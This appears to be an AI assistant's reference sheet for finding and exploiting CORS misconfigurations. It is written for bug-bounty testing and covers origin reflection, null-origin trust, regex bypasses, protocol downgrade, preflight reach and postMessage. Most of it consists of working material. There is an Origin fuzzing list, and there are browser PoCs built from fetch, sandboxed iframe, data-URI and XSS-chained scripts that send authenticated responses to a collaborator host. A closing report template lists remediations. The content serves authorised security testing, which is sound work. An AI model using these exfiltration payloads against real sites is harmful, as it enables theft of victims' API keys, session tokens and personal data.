Here is a **CORS vulnerability payload, detection, and exploitation reference** in the same grouped plain-text format as the previous lists. The core test cases are drawn from PortSwigger CORS labs, PayloadsAllTheThings, and bug-bounty CORS hunting skills. Replace `evil.example`, `attacker.example`, `TARGET`, and `COLLABORATOR_DOMAIN` with your own domains and OAST listener.

The critical rule before testing: **curl does not enforce CORS**. A reflected `Access-Control-Allow-Origin` header in curl output is only a signal. A finding is real only when a browser PoC shows the response body is readable from an attacker-controlled origin while the victim is authenticated.

---

## 1. Origin Reflection — Arbitrary Origin + ACAC: true (Classic High)

The server echoes any `Origin` header into `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. Any site can read authenticated responses.

**Origin payloads to send in Repeater / Intruder:**

```text
https://evil.example
http://evil.example
https://attacker.example
https://evil.example:443
https://evil.example:8443
https://evil.example/
https://evil.example/path
https://evil.example?x=1
https://evil.example#x
```

**Detection (curl):**

```text
GET /api/me HTTP/1.1
Host: TARGET
Origin: https://evil.example
Cookie: session=<valid>
```

Vulnerable response:

```text
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
```

**Browser PoC (must be hosted on evil.example, victim authenticated to TARGET):**

```html
<script>
fetch("https://TARGET/api/me", {credentials:"include"})
  .then(r => r.text())
  .then(d => fetch("https://COLLABORATOR_DOMAIN/?d="+encodeURIComponent(d)));
</script>
```

If the browser shows `BLOCKED` or a TypeError, it is **not exploitable**, regardless of what curl showed.


## 2. Null Origin Trust

The server allows `Access-Control-Allow-Origin: null` with `ACAC: true`. A sandboxed iframe, `data:` URI, `file://` page, or some cross-origin redirects send `Origin: null`, so any page can read authenticated data.

**Origin payload:**

```text
null
NULL
Null
null:80
```

**Detection (curl):**

```text
GET /api/me HTTP/1.1
Host: TARGET
Origin: null
Cookie: session=<valid>
```

Vulnerable response:

```text
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

**Browser PoC — sandboxed iframe (recommended, PortSwigger official approach):**

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://TARGET/api/me',true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
      location='https://COLLABORATOR_DOMAIN/?key='+encodeURIComponent(this.responseText);
    };
  </script>">
</iframe>
```

**Browser PoC — data URI:**

```html
<iframe sandbox="allow-scripts allow-top-navigation"
  src="data:text/html,<script>
    fetch('https://TARGET/api/me',{credentials:'include'})
    .then(r=>r.text())
    .then(d=>location='https://COLLABORATOR_DOMAIN/?d='+encodeURIComponent(d));
  </script>">
</iframe>
```

**Sandbox attribute note:** `allow-scripts allow-top-navigation` produces a null origin. Adding `allow-same-origin` keeps the parent origin and will **not** send `Origin: null`.


## 3. Subdomain / Trusted-Origin Regex Bypass — Payload per Flaw Class

The right payload depends on **which regex flaw** the server has. Sending the wrong bypass class produces false negatives. Identify the flaw from the server’s behavior, then use the matching origin.

**3a. Suffix match flaw — server allows `*target.com` (missing dot separator)**

```text
https://eviltarget.com
https://attacker-target.com
https://not-target.com
```

**3b. Prefix match flaw — server allows `target.com*` (missing end anchor)**

```text
https://target.com.evil.example
https://target.com.attacker.example
https://target.com-evil.example
```

**3c. Missing end-anchor `$` — regex matches a prefix**

```text
https://x.target.com.evil.example
https://anything.target.com.attacker.example
```

**3d. Unescaped dot in regex — `.` matches any character**

Intended `^https://app.target.com$` becomes `^https://app.target.com$` where `.` matches any char:

```text
https://appxtargetxcom
https://appXtargetXcom
https://app-target-com
https://app.target.com
```

The exploit depends on registering a domain that matches the widened pattern, such as `appxtargetxcom`.

**3e. Naive `contains("target.com")` — pre-domain confusion**

```text
https://target.com.evil.example
https://eviltarget.com
https://evil-target.com
https://target.com@evil.example
```

**3f. Case and trailing-character variants**

```text
https://EVIL.TARGET.COM
https://evil.target.com.
https://evil.target.com:443
https://target.com%60.evil.example
https://target.com`evil.example
```

Some parsers treat backticks or unusual characters as part of the host; confirm the browser actually sends the origin before relying on it.

**3g. Subdomain trust + XSS chain**

If the server trusts `*.target.com` and you can find an XSS on any forgotten subdomain, host the CORS exploit **on that subdomain**. The request then comes from an allowed origin and reads the main API.

```text
https://forgotten-sub.target.com/?xss=<script>fetch('https://TARGET/api/me',{credentials:'include'}).then(r=>r.text()).then(d=>location='https://COLLABORATOR_DOMAIN/?d='+encodeURIComponent(d))</script>
```

**3h. Subdomain takeover → trusted origin**

If a dangling subdomain that matches the CORS allowlist can be taken over, the exploit is hosted on the taken-over subdomain. The CORS policy trusts it by design.


## 4. Protocol Downgrade — HTTP Origin Trusted on HTTPS Target

Some servers accept `http://` origins on an HTTPS endpoint, enabling a downgrade attack where an HTTP page (or an XSS on an HTTP-only subdomain) can read HTTPS responses.

**Origin payloads:**

```text
http://evil.example
http://TARGET
http://sub.target.com
http://target.com:80
```

**Detection:**

```text
GET /api/me HTTP/1.1
Host: TARGET
Origin: http://evil.example
Cookie: session=<valid>
```

Vulnerable response:

```text
Access-Control-Allow-Origin: http://evil.example
Access-Control-Allow-Credentials: true
```

**PoC:** host the exploit on an HTTP-only origin or use a mixed-content-tolerant context. If the browser blocks active mixed content, the practical exploit path is usually an XSS on an HTTP subdomain that the CORS policy trusts.


## 5. Wildcard Origin — What Is and Is Not Exploitable

`Access-Control-Allow-Origin: *` **cannot** be combined with `Access-Control-Allow-Credentials: true`. Browsers refuse to expose the response body for a credentialed fetch when the ACAO is `*`.

**Wildcard is only interesting if:**

- The endpoint serves **sensitive data without authentication**, or
- The server **reflects the request Origin instead of returning `*`** while still claiming wildcard behavior — this is a common framework bug where wildcard + credentials is implemented by echoing the origin.

**Test for the “wildcard + credentials reflection” bug:**

```text
Origin: https://evil.example
```

If the response is:

```text
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
```

then it is **not** a wildcard issue — it is origin reflection (Section 1) and is exploitable. If the response is:

```text
Access-Control-Allow-Origin: *
```

then credentialed cross-origin reads are blocked by the browser. Do not report this as High unless the data is sensitive without a session.


## 6. Preflight (OPTIONS) Gating and Write-Path Reach

Non-simple requests (custom headers, `PUT`/`DELETE`/`PATCH`, non-simple `Content-Type`) trigger a CORS preflight. If the preflight reflects arbitrary methods and headers for an attacker origin, the attacker can drive state-changing requests that JSON/SameSite would otherwise block.

**Preflight test:**

```text
OPTIONS /api/account/email HTTP/1.1
Host: TARGET
Origin: https://evil.example
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: x-custom-auth, content-type
Cookie: session=<valid>
```

Vulnerable response:

```text
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: PUT
Access-Control-Allow-Headers: x-custom-auth, content-type
```

**Test both the preflight and the real GET/POST.** Some servers reflect the origin on `OPTIONS` but not on the actual request, or vice versa. The read path is usually the higher-value bug; the preflight confirms write-path reach.


## 7. postMessage with Missing or Loose Origin Check

A `postMessage` listener that processes `event.data` without strictly validating `event.origin` can be a CORS-adjacent data-theft vector. This is not strictly a CORS header misconfiguration, but it is frequently tested in the same scope and can produce the same impact: an attacker page receiving sensitive data from a trusted origin.

**Attacker page:**

```html
<iframe id="t" src="https://TARGET/page"></iframe>
<script>
window.addEventListener("message", e => {
  fetch("https://COLLABORATOR_DOMAIN/?d="+encodeURIComponent(JSON.stringify(e.data)));
});
setTimeout(() => {
  document.getElementById("t").contentWindow.postMessage("getData", "*");
}, 1500);
</script>
```

**What to look for in the target’s listener code:**

```javascript
window.addEventListener("message", e => {
  // vulnerable if e.origin is not checked, or checked with includes()/startsWith()
  // and e.data is written to a sensitive sink or returned to the sender
});
```

A loose check such as `e.origin.includes("target.com")` or `e.origin.startsWith("https://target.com")` can be bypassed with the same origin-confusion domains used in Section 3.


## 8. Burp Intruder Payload List — Origin Header Fuzzing

Load these lines into Intruder’s Simple list, targeting an authenticated endpoint that returns sensitive data. Place the `Origin` header as the injection point. Use `Grep - Match` rules: `Access-Control-Allow-Origin.*evil` and `Access-Control-Allow-Credentials: true`.

```text
https://evil.example
http://evil.example
https://attacker.example
null
NULL
http://TARGET
http://sub.TARGET
https://eviltarget.com
https://evil-target.com
https://attacker-target.com
https://target.com.evil.example
https://target.com.attacker.example
https://target.com-evil.example
https://x.target.com.evil.example
https://anything.target.com.attacker.example
https://appxtargetxcom
https://appXtargetXcom
https://eviltarget.com
https://target.com@evil.example
https://EVIL.TARGET.COM
https://evil.target.com:443
https://target.com%60.evil.example
https://target.com`evil.example
https://evil.example/
https://evil.example:8443
https://evil.example?x=1
https://evil.example#x
```

**Intruder strategy:** First send the arbitrary origin (`https://evil.example`) and check for reflection plus `ACAC: true`. If reflected but not exploitable (e.g., `ACAO: *`), the finding is likely Informational. If blocked, move to the regex-bypass class that matches the server’s validation flaw — do not cycle through all payloads blindly, because the server’s behavior usually reveals which class applies.


## 9. Final Report Template

**Title**  
CORS Misconfiguration in `[endpoint]` leading to credentialed cross-origin data theft

**Severity**  
`[High / Medium]` — High only if a browser PoC shows a credentialed cross-origin read of sensitive data.

**Summary**  
The endpoint at `[endpoint]` returns `Access-Control-Allow-Origin` reflecting an attacker-controlled origin together with `Access-Control-Allow-Credentials: true`, allowing any website to read authenticated responses on behalf of a logged-in victim.

**Affected Asset**  
- URL: `https://[target]/[api-path]`
- Header: `Origin`
- Misconfiguration class: `[Origin reflection / Null origin / Regex bypass / Protocol downgrade / Preflight reflection]`

**Steps to Reproduce**  
1. Authenticate as a test user and identify an endpoint returning sensitive data (API key, PII, CSRF token).
2. Send the request with `Origin: [payload from sections 1–4]`.
3. Observe `Access-Control-Allow-Origin: [attacker origin]` and `Access-Control-Allow-Credentials: true`.
4. Host the browser PoC on an attacker-controlled origin, authenticate the victim to the target, and confirm the response body is readable and exfiltrated to an OAST listener.

**Impact**  
- Read authenticated API responses, including API keys, session tokens, PII, and CSRF tokens.
- Chain to account takeover or state-changing actions if the preflight allows writes.
- One-click mass exfiltration if the victim visits the attacker page while authenticated.

**Remediation**  
- Validate `Origin` against an **exact allowlist** using strict string comparison, not regex or `contains`.
- Never reflect arbitrary origins. If multiple origins are needed, use a server-side mapping table.
- Do not allow `null` as a trusted origin.
- Do not combine wildcard `*` with credentials.
- Validate scheme and port, not just hostname.
- Reject requests with missing or malformed `Origin` unless the endpoint is intentionally public.

**References**  
- PortSwigger Web Security Academy: CORS labs (trusted null origin, trusted insecure protocols, basic origin reflection).
- PayloadsAllTheThings: CORS Misconfiguration.
- HackerOne disclosed reports on CORS origin reflection and null-origin chains.


**Sources used for this reference**  
PortSwigger CORS documentation and labs; PayloadsAllTheThings CORS Misconfiguration; HUNT-CORS hunting methodology; Decepticon CORS playbook and misconfiguration matrix; CORS Quickstart origin payload list and sandbox notes; protocol-downgrade and null-origin specific references.
